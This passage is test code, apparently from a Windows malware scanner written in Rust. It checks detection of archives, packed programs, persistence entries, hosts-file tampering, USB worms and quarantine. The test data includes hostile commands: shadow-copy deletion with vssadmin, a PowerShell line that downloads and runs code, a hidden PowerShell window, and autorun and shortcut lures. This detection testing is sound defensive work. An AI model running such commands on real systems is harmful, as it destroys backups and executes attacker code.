    assert_eq!(sys::files_in_command(&format!("rundll32.exe {},Start", b.display())), [b.clone()]);
    let _ = sys::autostart_files(); // reads the real Run keys without failing
    // unsigned program in a user-writable folder → suspicious, unless ignored
    let user = PathBuf::from(std::env::var("TEMP").unwrap()).join(format!("spiny-auto-{}.exe", std::process::id()));
    std::fs::write(&user, b"MZ unsigned").unwrap();
    assert_eq!(engine::autostart_findings(&[user.clone()], &HashSet::new()).len(), 1);
    let ignored = HashSet::from([hex::encode(Sha256::digest(b"MZ unsigned"))]);
    assert!(engine::autostart_findings(&[user.clone()], &ignored).is_empty());
    std::fs::remove_file(user).unwrap();
}

#[test]
fn rules_roundtrip_in_same_process() {
    let (a, _) = update::compile_rules("rule A { strings: $a = \"aaaa\" condition: $a }");
    let (b, _) = update::compile_rules("rule B { strings: $a = \"bbbb\" condition: $a }");
    let (sa, sb) = (a.serialize().unwrap(), b.serialize().unwrap());
    let ra = yara_x::Rules::deserialize(&sa);
    let rb = yara_x::Rules::deserialize(&sb);
    assert!(ra.is_ok(), "{:?}", ra.err());
    assert!(rb.is_ok(), "{:?}", rb.err());
}

#[test]
fn malicious_script_found_inside_zip() {
    let d = tmp();
    std::fs::write(d.join("run.bat"), b"@echo off\r\nvssadmin delete shadows /all /quiet\r\n").unwrap();
    std::fs::write(d.join("pack.zip"), zip_bytes(&[("x.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://e/a')")])).unwrap();
    std::fs::write(d.join("ok.ps1"), b"Get-ChildItem").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Script: Deletes shadow copies (ransomware)", "run.bat"),
        t("threat", "Script: Downloads and runs code", "pack.zip > x.ps1"),
    ]);
}

#[test]
fn known_folders_exist() {
    let [dl, desk, startup] = sys::known_folders().unwrap();
    assert!(dl.is_absolute() && desk.is_absolute() && startup.ends_with("Startup"), "{dl:?} {desk:?} {startup:?}");
}


/// Matches of a YARA source file (SPINY_YAR) on signed programs in System32 and Program Files, per rule.
/// Run by hand: SPINY_YAR=rules.yar cargo test --release yara_noise -- --ignored --nocapture
#[test]
#[ignore]
fn yara_noise() {
    let t = std::time::Instant::now();
    let (rules, skipped) = update::compile_rules(&std::fs::read_to_string(std::env::var("SPINY_YAR").unwrap()).unwrap());
    println!("{} rules ({skipped} skipped), compiled in {:?}", rules.iter().len(), t.elapsed());
    let mut scanner = yara_x::Scanner::new(&rules);
    let (mut counts, mut n, t) = (BTreeMap::new(), 0, std::time::Instant::now());
    for dir in [r"C:\Windows\System32", r"C:\Program Files"] {
        for e in walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file()) {
            if e.metadata().map_or(true, |m| m.len() > 32 << 20) { continue }
            let Ok(data) = std::fs::read(e.path()) else { continue };
            n += 1;
            if let Ok(r) = scanner.scan(&data) {
                for m in r.matching_rules() {
                    let c = counts.entry(m.identifier().to_string()).or_insert((0, String::new()));
                    c.0 += 1;
                    if c.0 == 1 { c.1 = e.path().display().to_string() }
                }
            }
        }
    }
    println!("{n} files in {:?}, {} rules matched", t.elapsed(), counts.len());
    for (k, (c, ex)) in counts { println!("{c:>6} {k}: {ex}") }
}

#[test]
fn process_start_known_program_is_stopped() {
    let d = tmp();
    let exe = d.join("fake.exe");
    std::fs::copy(std::env::var("SystemRoot").unwrap() + r"\System32\ping.exe", &exe).unwrap();
    let mut s = sigs(None);
    s.known.insert(&hex::encode(Sha256::digest(std::fs::read(&exe).unwrap())), "Test-Fake");
    let mut child = std::process::Command::new(&exe).args(["-n", "30", "127.0.0.1"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    let mut scanner = engine::Scanners::new(&s);
    let (found, stopped) = engine::check_process(child.id(), &exe, &s, &mut scanner, &mut Default::default(), &HashSet::new());
    assert!(stopped);
    assert_eq!(found.iter().map(|f| f.name.as_str()).collect::<Vec<_>>(), ["Test-Fake"]);
    assert_eq!(child.wait().unwrap().code(), Some(1)); // our exit code, not ping's
}

#[test]
fn process_start_command_line_is_flagged() {
    let ps = PathBuf::from(std::env::var("SystemRoot").unwrap() + r"\System32\WindowsPowerShell\v1.0\powershell.exe");
    // the rule text only sits in a comment, so nothing really runs
    let mut child = std::process::Command::new(&ps).args(["-NoProfile", "-Command", "Start-Sleep 30 # vssadmin delete shadows /all"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    assert!(sys::command_line(child.id()).unwrap().contains("vssadmin delete shadows"));
    let s = sigs(None);
    let mut scanner = engine::Scanners::new(&s);
    let (found, stopped) = engine::check_process(child.id(), &ps, &s, &mut scanner, &mut Default::default(), &HashSet::new());
    assert!(found[0].name.starts_with("Script: Deletes shadow copies (ransomware) (command line: "), "{found:?}");
    assert!(stopped);
    child.wait().unwrap();
}

// WinRAR 7 archives of bad.bin (= BAD): plain, password on the data, password on the headers too
const RAR_PLAIN: &str = "526172211a0701003392b5e50a010506000501018080009e7a4e9b2302030b970004970020a5509bfa800000076261642e62696e0a03024cb94206977edd0170726574656e642074686973206973206d616c776172651d77565103050400";
const RAR_ENC: &str = "526172211a0701003392b5e50a010506000501018080003dc3077c5402033ca00004970020297aa6fa800000076261642e62696e300100030f77ec2b8abc3ebff0fbed08982a5bfb25c80febd13a2cb284ff4625e2d128761b2bd1732dfde5dacdf249b5930a03024cb94206977edd0112bfa7ea027f246098a400ad00b93a55b95ef0c7b6d596b5357cf7a05f9e665b1d77565103050400";
const RAR_HDR: &str = "526172211a070100c4a4f01721040000010fe3c7707897a945af21c0775406bac2fc782e505668f77c780f2f2a09bb464b2c56f869826560a2152f525ad131cc1a5c1125f02b8e74795ba6b510b4be06f630e102a04c98ec52504629ab0d0c73da6c602a7ce02bfd8657111230aa8b25bca4a8a028f79767d909a9ba87b1eb5319712c13c144e2d22ee2afa06486ed5bf14b52b7fbbe4d97e6838b9ed8977f1f78af4b81c804dc48ce220b7454a94df779de13a19f05c8b5be308a32fa7c1f6a1c089d6ba2a1bd0329814ff3b0036021d1e87f699e92cadc349e72c5e8db47a6d799e0d568af36e27d8afa01e0ccb5bcf1c74a1ea0524653701d48431010";

/// Packs `src/<member>` with Windows' bsdtar in the given format.
fn bsdtar(out: &Path, args: &[&str], src: &Path, member: &str) {
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    let ok = std::process::Command::new(tar).arg("-c").args(args).arg("-f").arg(out).arg("-C").arg(src).arg(member).status().unwrap();
    assert!(ok.success(), "{args:?}");
}

#[test]
fn archives_nested_three_deep_across_formats() {
    let d = tmp();
    let src = tmp();
    // outer.zip > mid.7z > inner.zip > bad.bin, plus a docx with an embedded payload
    std::fs::write(src.join("inner.zip"), zip_bytes(&[("bad.bin", BAD)])).unwrap();
    bsdtar(&src.join("mid.7z"), &["--format=7zip"], &src, "inner.zip");
    std::fs::write(d.join("outer.zip"), zip_bytes(&[("mid.7z", &std::fs::read(src.join("mid.7z")).unwrap())])).unwrap();
    std::fs::write(d.join("r.zip"), zip_bytes(&[("x.rar", &hex::decode(RAR_PLAIN).unwrap())])).unwrap();
    std::fs::write(d.join("doc.docx"), zip_bytes(&[("word/document.xml", b"<w/>"), ("word/embeddings/oleObject1.bin", BAD)])).unwrap();
    // one level too deep: a.zip > b.zip > c.zip > d.zip > bad.bin is not opened at the last step
    let deep = ["c.zip", "b.zip", "a.zip"].iter().fold(zip_bytes(&[("bad.bin", BAD)]), |inner, n| zip_bytes(&[(n, &inner)]));
    std::fs::write(d.join("deep.zip"), deep).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "doc.docx > word/embeddings/oleObject1.bin"),
        t("threat", "Test-Bad", "outer.zip > mid.7z > inner.zip > bad.bin"),
        t("threat", "Test-Bad", "r.zip > x.rar > bad.bin"),
    ]);
}

#[test]
fn more_bsdtar_formats() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    for (name, args) in [("p.img", &["--format=iso9660"][..]), ("p.cpio", &["--format=cpio"]), ("p.xar", &["--format=xar"]), ("p.tar.zst", &["--zstd"]),
                         ("p.zipx", &["--format=zip", "--options=zip:compression=store"])] {
        bsdtar(&d.join(name), args, &src, "bad.bin");
    }
    let paths: Vec<String> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(paths, ["p.cpio > bad.bin", "p.img > bad.bin", "p.tar.zst > bad.bin", "p.xar > bad.bin", "p.zipx > bad.bin"]);
}

#[test]
fn self_extractors_are_opened() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    bsdtar(&src.join("p.7z"), &["--format=7zip"], &src, "bad.bin");
    // a real (signed) program as the stub; its certificate sits before the appended archive, as in WinRAR's SFX
    let stub = std::fs::read(PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\find.exe")).unwrap();
    for (name, archive) in [("z.exe", zip_bytes(&[("bad.bin", BAD)])), ("s.exe", std::fs::read(src.join("p.7z")).unwrap()),
                            ("r.exe", hex::decode(RAR_PLAIN).unwrap())] {
        std::fs::write(d.join(name), [&stub[..], &archive].concat()).unwrap();
    }
    // a real zip self-extractor: the zip is written after the stub, so its offsets count from the start of the .exe
    let mut cur = std::io::Cursor::new(stub.clone());
    cur.set_position(stub.len() as u64);
    let mut z = zip::ZipWriter::new(cur);
    z.start_file("bad.bin", zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored)).unwrap();
    z.write_all(BAD).unwrap();
    std::fs::write(d.join("za.exe"), z.finish().unwrap().into_inner()).unwrap();
    std::fs::write(d.join("plain.exe"), &stub).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "r.exe > bad.bin"),
        t("threat", "Test-Bad", "s.exe > bad.bin"),
        t("threat", "Test-Bad", "z.exe > bad.bin"),
        t("threat", "Test-Bad", "za.exe > bad.bin"),
    ]);
}

#[test]
fn encrypted_archives_from_the_internet() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    bsdtar(&src.join("e.zip"), &["--format=zip", "--options=zip:encryption=zipcrypt", "--passphrase=secret"], &src, "bad.bin");
    let enc_zip = std::fs::read(src.join("e.zip")).unwrap();
    for (name, data) in [("e.zip", enc_zip.clone()), ("e.rar", hex::decode(RAR_ENC).unwrap()), ("h.rar", hex::decode(RAR_HDR).unwrap()),
                         ("plain.rar", hex::decode(RAR_PLAIN).unwrap()), ("local.zip", enc_zip)] {
        std::fs::write(d.join(name), data).unwrap();
        if name != "local.zip" {
            std::fs::write(format!("{}:Zone.Identifier", d.join(name).display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
        }
    }
    let name = "Encrypted archive (password-protected) from the internet";
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("suspicious", name, "e.rar"), t("suspicious", name, "e.zip"), t("suspicious", name, "h.rar"),
        t("threat", "Test-Bad", "plain.rar > bad.bin"),
    ]);
}

/// A hand-built 64-bit PE: (name, characteristics, raw bytes) per section, the entry point in section `ep`,
/// no imports or resources, then `tail` appended.
fn tiny_pe(sections: &[(&str, u32, Vec<u8>)], ep: usize, tail: &[u8]) -> Vec<u8> {
    let mut f = vec![0u8; 0x400];
    f[..2].copy_from_slice(b"MZ");
    f[0x3c] = 0x40;
    f[0x40..0x44].copy_from_slice(b"PE\0\0");
    let put = |f: &mut Vec<u8>, o: usize, v: &[u8]| f[o..o + v.len()].copy_from_slice(v);
    put(&mut f, 0x44, &0x8664u16.to_le_bytes());
    put(&mut f, 0x46, &(sections.len() as u16).to_le_bytes());
    put(&mut f, 0x54, &240u16.to_le_bytes());
    let opt = 0x58;
    put(&mut f, opt, &0x20bu16.to_le_bytes());
    put(&mut f, opt + 16, &(0x1000 * (ep as u32 + 1)).to_le_bytes());
    put(&mut f, opt + 108, &16u32.to_le_bytes());
    for (i, (name, chars, raw)) in sections.iter().enumerate() {
        let s = opt + 240 + 40 * i;
        let ptr = f.len() as u32;
        put(&mut f, s, name.as_bytes());
        put(&mut f, s + 8, &(raw.len() as u32).to_le_bytes());
        put(&mut f, s + 12, &(0x1000 * (i as u32 + 1)).to_le_bytes());
        put(&mut f, s + 16, &(raw.len() as u32).to_le_bytes());
        put(&mut f, s + 20, &ptr.to_le_bytes());
        put(&mut f, s + 36, &chars.to_le_bytes());
        f.extend(raw);
    }
    f.extend(tail);
    f
}

#[test]
fn unusual_program_structure_from_the_internet() {
    let d = tmp();
    let mut x = 0x2545F4914F6CDD1Du64;
    let noise: Vec<u8> = (0..8192).map(|_| { x ^= x << 13; x ^= x >> 7; x ^= x << 17; x as u8 }).collect();
    let code = vec![0xc3u8; 512];
    let rx = 0x6000_0020; // code, read, execute
    let samples = [
        // crypted: random bytes in a nameless writable code section that holds the entry point
        ("crypted.exe", tiny_pe(&[(".text", rx, code.clone()), ("", rx | 0x8000_0000, noise.clone())], 1, b"")),
        // a dropper: an ordinary stub with a second program appended
        ("dropper.exe", tiny_pe(&[(".text", rx, code.clone())], 0, &[&b"MZ\x90\0"[..], &[0; 60], b"This program cannot be run in DOS mode", &[0; 2000]].concat())),
        // plain small program: no imports and no version info alone stay under the threshold
        ("plain.exe", tiny_pe(&[(".text", rx, code.clone())], 0, b"")),
    ];
    for (name, data) in &samples {
        let p = d.join(name);
        std::fs::write(&p, data).unwrap();
        std::fs::write(format!("{}:Zone.Identifier", p.display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
    }
    let unusual: Vec<(String, String)> = run(&d, &sigs(None), None, &HashSet::new()).into_iter()
        .filter(|f| f.1.starts_with("Unusual")).map(|f| (f.2, f.1)).collect();
    assert_eq!(unusual, [
        ("crypted.exe".into(), "Unusual program structure (score 12: no imports, entry point in the last section, packed or encrypted code, writable code section, odd section names, no version info or manifest)".into()),
        ("dropper.exe".into(), "Unusual program structure (score 7: no imports, program appended after the end, no version info or manifest)".into()),
    ]);
}

/// Memory scan of this PC's running processes with the quick scan's signatures: time, RAM and what it flags.
/// Run by hand: cargo test --release memory_scan_bench -- --ignored --nocapture
#[test]
#[ignore]
fn memory_scan_bench() {
    let sigs = update::load_sigs(&store::data_dir(), std::env::var("SPINY_LIGHT").is_err());
    let progs = sys::running_programs();
    let (t0, before, done) = (std::time::Instant::now(), ram_mb(), AtomicBool::new(false));
    let (found, peak) = std::thread::scope(|s| {
        let peak = s.spawn(|| { let mut m = 0; while !done.load(std::sync::atomic::Ordering::Relaxed) { m = m.max(ram_mb()); std::thread::sleep(std::time::Duration::from_millis(50)); } m });
        let found = engine::scan_memory(&progs, &sigs, &AtomicBool::new(false));
        done.store(true, std::sync::atomic::Ordering::Relaxed);
        (found, peak.join().unwrap())
    });
    println!("memory scan of {} programs in {:?}, ram {before} MB, peak {peak} MB", progs.len(), t0.elapsed());
    for f in found {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
}

#[test]
fn quarantine_stops_program_and_its_autostart() {
    let d = tmp();
    let exe = d.join("evil.exe");
    std::fs::copy(std::env::var("SystemRoot").unwrap() + r"\System32\ping.exe", &exe).unwrap();
    let mut child = std::process::Command::new(&exe).args(["-n", "60", "127.0.0.1"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    let name = format!("spiny-test-{}", std::process::id());
    let run = r"Software\Microsoft\Windows\CurrentVersion\Run";
    sys::add_autostart("HKCU", run, &name, &format!("\"{}\" -silent", exe.display()));
    std::thread::sleep(std::time::Duration::from_millis(300));
    let q = d.join("q");
    let qid = store::quarantine(&exe.to_string_lossy(), "Test", &q).unwrap();
    assert!(!exe.exists());
    assert!(child.try_wait().unwrap().is_some() || child.wait().is_ok()); // stopped
    assert!(!sys::autostart_entries().iter().any(|e| e.2 == name));
    store::restore(&qid, &q, &d.join("ignore.json")).unwrap();
    assert!(exe.exists());
    let back = sys::autostart_entries().into_iter().any(|e| e.2 == name);
    sys::remove_autostart_of(&exe); // clean up before asserting
    assert!(back);
}

/// Where the RAM of the ClamAV rule set goes: 50k converted rules as they are, with a trivial condition, and
/// with short names. Run by hand: cargo test --release clam_rule_ram -- --ignored --nocapture
#[test]
#[ignore]
fn clam_rule_ram() {
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let pick = std::env::var("SPINY_PICK").unwrap_or_default(); // "regex", "wide", or empty for the first rules
    let lines: Vec<&str> = src.lines().skip(1).filter(|l| match pick.as_str() {
        "regex" => l.contains("/s "), "wide" => l.contains(" wide") && !l.contains("/s "), _ => true,
    }).take(50_000).collect();
    let variants: [(&str, Box<dyn Fn(&str) -> String>); 3] = [
        ("as converted", Box::new(|l: &str| l.to_string())),
        ("condition = any of them", Box::new(|l: &str| format!("{} condition: any of them }}", &l[..l.find("condition:").unwrap()]))),
        ("no meta", Box::new(|l: &str| { let a = l.find("meta:").unwrap(); let b = l.find("strings:").unwrap(); format!("{}{}", &l[..a], &l[b..]) })),
    ];
    for (name, f) in variants {
        let text: String = lines.iter().map(|l| f(l) + "\n").collect();
        let (rules, _) = update::compile_rules(&format!("import \"pe\"\n{text}"));
        let bytes = rules.serialize().unwrap();
        drop(rules);
        let before = ram_mb();
        let r = yara_x::Rules::deserialize(&bytes).unwrap();
        let loaded = ram_mb();
        let s = yara_x::Scanner::new(&r);
        println!("{name}: {} rules, file {} MB, loaded +{} MB, scanner +{} MB", r.iter().len(), bytes.len() >> 20, loaded - before, ram_mb() - loaded);
        drop(s);
    }
}

/// All converted ClamAV rules split into N separately compiled sets: total RAM and scan time of 300 files.
/// Run by hand: SPINY_SHARDS=4 cargo test --release clam_shards -- --ignored --nocapture
#[test]
#[ignore]
fn clam_shards() {
    let n: usize = std::env::var("SPINY_SHARDS").map_or(1, |v| v.parse().unwrap());
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let lines: Vec<&str> = src.lines().skip(1).collect();
    let per = lines.len().div_ceil(n);
    let blobs: Vec<Vec<u8>> = lines.chunks(per).map(|c| {
        let text: String = c.iter().map(|l| format!("{l}\n")).collect();
        update::compile_rules(&format!("import \"pe\"\n{text}")).0.serialize().unwrap()
    }).collect();
    let before = ram_mb();
    let sets: Vec<yara_x::Rules> = blobs.iter().map(|b| yara_x::Rules::deserialize(b).unwrap()).collect();
    let loaded = ram_mb();
    let mut scanners: Vec<yara_x::Scanner> = sets.iter().map(yara_x::Scanner::new).collect();
    let files: Vec<Vec<u8>> = walkdir::WalkDir::new(r"C:\Program Files\Git").into_iter().flatten().filter(|e| e.file_type().is_file())
        .filter_map(|e| std::fs::read(e.path()).ok()).filter(|d| d.len() < 32 << 20).take(300).collect();
    let t = std::time::Instant::now();
    let hits: usize = files.iter().map(|d| scanners.iter_mut().map(|s| s.scan(d).map_or(0, |r| r.matching_rules().len())).sum::<usize>()).sum();
    println!("{n} shards: files {} MB, loaded +{} MB, scanners +{} MB, 300 files in {:?}, {hits} hits",
             blobs.iter().map(|b| b.len()).sum::<usize>() >> 20, loaded - before, ram_mb() - loaded, t.elapsed());
}

#[test]
fn persistence_entries() {
    let d = tmp();
    let exe = d.join("updater.exe");
    std::fs::write(&exe, b"MZ unsigned").unwrap();
    let p = |source: &str, command: String, alarm| sys::Persist { source: source.into(), command, alarm };
    let entries = [
        p("Scheduled task \\Updater", format!("\"{}\" /silent", exe.display()), None),
        p("Scheduled task \\Cleanup", "cmd.exe /c vssadmin delete shadows /all /quiet".into(), None),
        p("WMI subscription Evil", "powershell -w hidden -c calc".into(), Some(("suspicious", "WMI event subscription runs a command"))),
        p("Scheduled task \\Normal", r"C:\Windows\System32\defrag.exe -c".into(), None),
        p("Scheduled task \\ChromeTask", r"cmd /c start chrome --load-extension=C:\Users\x\AppData\Local\ext".into(), None),
    ];
    let mut got: Vec<(String, String)> = engine::persistence_findings(&entries, &HashSet::new()).into_iter().map(|f| (f.kind.to_string(), f.name)).collect();
    got.sort();
    assert_eq!(got, [
        ("suspicious".into(), "Suspicious script: Hidden PowerShell window (WMI subscription Evil)".into()),
        ("suspicious".into(), "Suspicious script: Starts the browser with a hidden extension (Scheduled task \\ChromeTask)".into()),
        ("suspicious".into(), "Unsigned program starts with Windows from a user folder (Scheduled task \\Updater)".into()),
        ("suspicious".into(), "WMI event subscription runs a command: powershell -w hidden -c calc (WMI subscription Evil)".into()),
        ("threat".into(), "Script: Deletes shadow copies (ransomware) (Scheduled task \\Cleanup)".into()),
    ]);
}

/// What the persistence checks list on this PC. Run by hand: cargo test --release persistence_on_this_pc -- --ignored --nocapture
#[test]
#[ignore]
fn persistence_on_this_pc() {
    let t = std::time::Instant::now();
    let reg = sys::persistence_registry();
    let reg_time = t.elapsed();
    let tasks = sys::persistence_tasks();
    println!("registry: {} entries in {reg_time:?}, tasks+WMI: {} entries in {:?}", reg.len(), tasks.len(), t.elapsed() - reg_time);
    let all: Vec<_> = reg.into_iter().chain(tasks).collect();
    let files: HashSet<PathBuf> = all.iter().flat_map(|e| sys::files_in_command(&e.command)).collect();
    println!("{} distinct files", files.len());
    let home = std::env::var("USERPROFILE").unwrap().to_lowercase();
    for e in all.iter().filter(|e| sys::files_in_command(&e.command).iter().any(|f| f.to_string_lossy().to_lowercase().starts_with(&home))) {
        println!("  in user folder: {} -> {}", e.source, e.command);
    }
    for f in engine::persistence_findings(&all, &HashSet::new()) {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
    // extra quick-scan cost of checking those files: first scan, then with the cache warm
    let s = update::load_sigs(&store::data_dir(), false);
    let dir = tmp();
    let cache = Cache::open(&dir.join("c.redb")).unwrap();
    for pass in ["cold", "warm"] {
        let t = std::time::Instant::now();
        engine::scan(files.iter().cloned(), &s, Some(&cache), &HashSet::new(), &AtomicBool::new(false), |_, _| {}, |f| println!("  scan: {} {} {}", f.kind, f.name, f.path));
        println!("{pass} scan of {} files: {:?}", files.len(), t.elapsed());
    }
}

#[test]
fn hosts_file_redirects() {
    let text = "# comment\n127.0.0.1 localhost\n0.0.0.0 ads.doubleclick.net tracker.example  # ad-block list\n\
                0.0.0.0 www.kaspersky.com\n10.1.2.3 accounts.google.com\n10.1.2.3 nas.home\n203.0.113.9 online.mybank.example\n\
                0.0.0.0 mybank.example\n";
    let got: Vec<(String, String)> = engine::hosts_findings(text, "hosts").into_iter().map(|f| (f.name, f.path)).collect();
    assert_eq!(got, [
        ("Hosts file redirects www.kaspersky.com to 0.0.0.0".into(), "hosts line 4".into()),
        ("Hosts file redirects accounts.google.com to 10.1.2.3".into(), "hosts line 5".into()),
        ("Hosts file redirects online.mybank.example to 203.0.113.9".into(), "hosts line 7".into()),
    ]);
}

#[test]
fn tampering_policies_proxy_and_user_root_certificate() {
    use windows_sys::Win32::Security::Cryptography::*;
    use windows_sys::Win32::System::Registry::*;
    let test = r"Software\SpinykitTest\";
    let set = |path: &str, name: &str, kind: u32, data: &[u8]| unsafe {
        assert_eq!(RegSetKeyValueW(HKEY_CURRENT_USER, sys::wide(format!("{test}{path}")).as_ptr(), sys::wide(name).as_ptr(), kind,
                                   data.as_ptr() as _, data.len() as u32), 0);
    };
    let wide_bytes = |s: &str| sys::wide(s).iter().flat_map(|c| c.to_le_bytes()).collect::<Vec<u8>>();
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr", REG_DWORD, &1u32.to_le_bytes());
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableRegistryTools", REG_DWORD, &0u32.to_le_bytes());
    let inet = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings";
    set(inet, "ProxyEnable", REG_DWORD, &1u32.to_le_bytes());
    set(inet, "ProxyServer", REG_SZ, &wide_bytes("127.0.0.1:8888"));
    // a self-signed root in a throwaway user store (adding one to the real Root store asks the user first)
    const CERT: &str = "308201983082013fa0030201020214421b2961c1ad7f83eb430a03238bf121aab9e072300a06082a8648ce3d04030230223120301e06035504030c175370696e796b69742054657374204d49544d20526f6f74301e170d3236313132373139343330385a170d3336313132343139343330385a30223120301e06035504030c175370696e796b69742054657374204d49544d20526f6f743059301306072a8648ce3d020106082a8648ce3d030107034200049ec1c252d7e4f648def6a3bb84bd9f9a6a4771fd924fdb8655b50831c278c168563ce9b47891d076886f4ae941fddfab4bda1479ad3ef8e30a7918ac9e3c6714a3533051301d0603551d0e04160414a6f192844ec8f7ca7dd641be085bdbc6ac846211301f0603551d23041830168014a6f192844ec8f7ca7dd641be085bdbc6ac846211300f0603551d130101ff040530030101ff300a06082a8648ce3d04030203470030440220370326d74e18c98926eb9fdbe6c639915a1c5c31c5868482c6481cd0ab2a916c022072c81a3ac61139b8d5a78d087e1103efad79031e8a118be86f8101f871e96502";
    let der = hex::decode(CERT).unwrap();
    let store_name = "SpinykitTestRoot";
    unsafe {
        let s = CertOpenStore(CERT_STORE_PROV_SYSTEM_REGISTRY_W, 0, 0, CERT_SYSTEM_STORE_CURRENT_USER, sys::wide(store_name).as_ptr() as _);
        assert!(!s.is_null());
        assert!(CertAddEncodedCertificateToStore(s, X509_ASN_ENCODING, der.as_ptr(), der.len() as u32, CERT_STORE_ADD_REPLACE_EXISTING, std::ptr::null_mut()) != 0);
        CertCloseStore(s, 0);
    }
    let d = tmp();
    std::fs::write(d.join("hosts"), "127.0.0.1 localhost\n").unwrap();
    let found = engine::tamper_findings(&d.join("hosts"), test, store_name);
    unsafe {
        RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(r"Software\SpinykitTest").as_ptr());
        RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(format!(r"Software\Microsoft\SystemCertificates\{store_name}")).as_ptr());
    }
    // HKLM is read as it is on this PC; only what the test planted is checked
    let mut got: Vec<String> = found.iter().filter(|f| f.path.contains("SpinykitTest") || f.path.starts_with("Certificate"))
        .map(|f| format!("{} {}", f.kind, f.name)).collect();
    got.sort();
    assert_eq!(got, [
        "suspicious Root certificate added for this user: Spinykit Test MITM Root",
        "suspicious Task Manager disabled by policy",
        "suspicious Web traffic goes through proxy 127.0.0.1:8888",
    ], "{found:?}");
}

/// What the tampering checks list on this PC. Run by hand: cargo test --release tamper_on_this_pc -- --ignored --nocapture
#[test]
#[ignore]
fn tamper_on_this_pc() {
    let hosts = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\drivers\etc\hosts");
    let t0 = std::time::Instant::now();
    let found = engine::tamper_findings(&hosts, "", "Root");
    println!("tamper checks in {:?}: {} findings", t0.elapsed(), found.len());
    for f in found {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
}

#[test]
fn free_ram_is_measured() {
    let mb = sys::free_ram_mb();
    assert!(mb > 0 && mb < 1 << 24, "{mb}");
}

#[test]
fn usb_drive_root() {
    let root = tmp();
    std::fs::create_dir(root.join("Photos")).unwrap();
    let hide = sys::wide(root.join("Photos"));
    assert!(unsafe { windows_sys::Win32::Storage::FileSystem::SetFileAttributesW(hide.as_ptr(), 2) } != 0);
    let lnk: Vec<u8> = r"C:\Windows\System32\cmd.exe /c start wscript ..\x.vbs & explorer Photos".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    std::fs::write(root.join("Photos.lnk"), &lnk).unwrap();
    std::fs::write(root.join("Readme.lnk"), &lnk).unwrap();
    std::fs::write(root.join("autorun.inf"), "[autorun]\r\nopen=setup.exe\r\nicon=setup.exe,0\r\n").unwrap();
    std::fs::create_dir(root.join("Docs")).unwrap();
    std::fs::write(root.join("Docs/notes.txt"), "hello").unwrap();
    std::fs::write(root.join("Docs/bad.exe"), BAD).unwrap();
    let mut got: Vec<(String, String)> = engine::drive_findings(&root).into_iter()
        .map(|f| (f.name, f.path.rsplit('\\').next().unwrap().to_string())).collect();
    got.sort();
    assert_eq!(got, [
        ("Shortcut on the drive runs a script host".into(), "Readme.lnk".into()),
        ("USB worm: shortcut stands in for a hidden folder".into(), "Photos.lnk".into()),
        ("autorun.inf starts a program: setup.exe".into(), "autorun.inf".into()),
    ]);
    // the normal checks only see programs, scripts, shortcuts and documents
    let mut files: Vec<String> = engine::drive_files(&root).map(|p| p.file_name().unwrap().to_string_lossy().into()).collect();
    files.sort();
    assert_eq!(files, ["Photos.lnk", "Readme.lnk", "bad.exe"]);
    let mut mask = 0;
    assert!(!sys::new_drives(&mut mask).is_empty()); // C: at least
    assert!(sys::new_drives(&mut mask).is_empty()); // nothing new since
}

#[test]
fn only_fixed_disks_are_memory_mapped() {
    let windows = PathBuf::from(std::env::var("SystemRoot").unwrap()).join("notepad.exe");
    assert!(!sys::can_vanish(&windows));
    assert!(sys::can_vanish(Path::new(r"\\server\share\x.exe")));
    assert!(sys::can_vanish(Path::new(r"\\?\UNC\server\share\x.exe")));
}

#[test]
fn upx_packed_program_is_scanned_unpacked() {
    let d = tmp();
    // packed, the marker is there once; only unpacking (a 12-byte copy) makes "SPINY_MARKERSPINY_MARKER"
    let packed = crate::unpack::nrv2b_pack(b"MZ..SPINY_MARKER", &[(12, 12)]);
    let mut pe = tiny_pe(&[("UPX0", 0xE000_0080, vec![]), ("UPX1", 0xE000_0040, packed.clone())], 1, &[]);
    let mut head = b"UPX!\x0d\x09\x02\x08".to_vec(); // magic, version, format, method 2 (NRV2B), level
    head.extend([0; 8]);
    head.extend(28u32.to_le_bytes()); // unpacked size
    head.extend((packed.len() as u32).to_le_bytes());
    pe[0x300..0x300 + head.len()].copy_from_slice(&head);
    std::fs::write(d.join("packed.exe"), &pe).unwrap();
    let s = sigs(Some(r#"rule Spiny_Twice { strings: $a = "SPINY_MARKERSPINY_MARKER" condition: $a }"#));
    let found = run(&d, &s, None, &HashSet::new());
    assert!(found.contains(&t("threat", "YARA: Spiny_Twice (inside UPX-packed code)", "packed.exe")), "{found:?}");
}

#[test]
